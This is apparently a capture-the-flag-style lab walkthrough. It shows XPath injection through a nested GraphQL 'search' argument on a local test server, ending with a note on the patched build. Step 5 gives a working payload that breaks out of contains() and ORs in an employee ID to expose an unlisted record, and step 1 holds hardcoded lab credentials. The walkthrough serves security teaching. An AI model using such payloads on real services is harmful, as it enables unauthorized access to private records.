# GQL-01 · Workplace GraphQL: an argument on a nested field

**Goal:** make a department's staff list return the unlisted contractor Lucas Moreau (E1198).
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** GraphQL, `http://127.0.0.1:8780/graphql`.

1. Get an API token:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Introspection is on. Ask for the fields of `Department`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "{ __type(name: \"Department\") { fields { name args { name type { name kind } } } } }"}
   ```

   `Department` has `code`, `name`, `headcount` and a field with its own argument: `staff(search: String)`. The
   root field is `department(code: DepartmentCode!)`, and `DepartmentCode` is an enum of the 14 department codes.
3. List Engineering. Save the body below as `staff.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($s: String) { department(code: ENG) { name headcount staff(search: $s) { id displayName title department } } }",
    "variables": {"s": "a"}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @staff.json http://127.0.0.1:8780/graphql
   ```

   The listed engineers whose name contains an "a" come back.
4. Test both arguments. `department(code: "ENG'")` never reaches a resolver: GraphQL refuses it
   (`Enum 'DepartmentCode' cannot represent non-enum value`). The nested `search` is a plain string: with
   `"s": "O'Brien"` the response has `"data": {"department": null}` and an error on the path
   `["department", "staff"]` with `extensions.code` `QUERY_ERROR` ("The staff list could not be loaded."). The value
   is part of the query
   `/directory/employee[@listed='true' and department/@ref='{code}' and contains(name/display,'{search}')]`.
5. Close `contains()` and add an alternative that `and` cannot hold back:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "query ($s: String) { department(code: ENG) { name staff(search: $s) { id displayName title department } } }",
    "variables": {"s": "zz') or @id='E1198' or contains(name/display,'zz"}}
   ```

   The predicate reads `(listed and ENG and contains(…,'zz')) or @id='E1198' or contains(…,'zz')`, so the staff list
   holds Lucas Moreau, Programme Manager in Corporate Development. The lab is solved.
6. The patched build binds `$code` and `$search` in the staff resolver and drops unlisted records: the same
   request returns an empty list.
